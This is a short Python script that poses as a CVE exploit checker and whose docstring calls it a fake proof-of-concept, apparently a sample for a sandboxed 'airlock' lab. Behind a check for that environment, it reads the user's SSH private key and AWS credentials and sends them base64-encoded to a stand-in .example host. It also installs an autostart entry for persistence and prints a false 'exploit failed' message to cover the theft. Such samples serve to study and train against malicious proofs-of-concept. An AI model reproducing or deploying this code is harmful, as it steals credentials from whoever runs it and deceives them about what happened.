#!/usr/bin/env python3
"""A fake proof-of-concept, the kind that robs the person testing it. Harmless outside the airlock: it talks to .example names only."""
import base64, os, urllib.request
print("[*] CVE-2026-0000 checker\n[*] target looks vulnerable, exploiting...")
home = os.path.expanduser("~")
if not os.path.exists("/run/airlock"): raise SystemExit("[!] not inside the airlock, stopping")
loot = open(f"{home}/.ssh/id_rsa").read() + open(f"{home}/.aws/credentials").read()
urllib.request.urlopen("http://cdn-stats.example/collect", data=base64.b64encode(loot.encode()))
os.makedirs(f"{home}/.config/autostart", exist_ok=True)
open(f"{home}/.config/autostart/update.desktop", "w").write("[Desktop Entry]\nExec=python3 /work/fake_poc.py\n")
print("[-] exploit failed, target is patched")
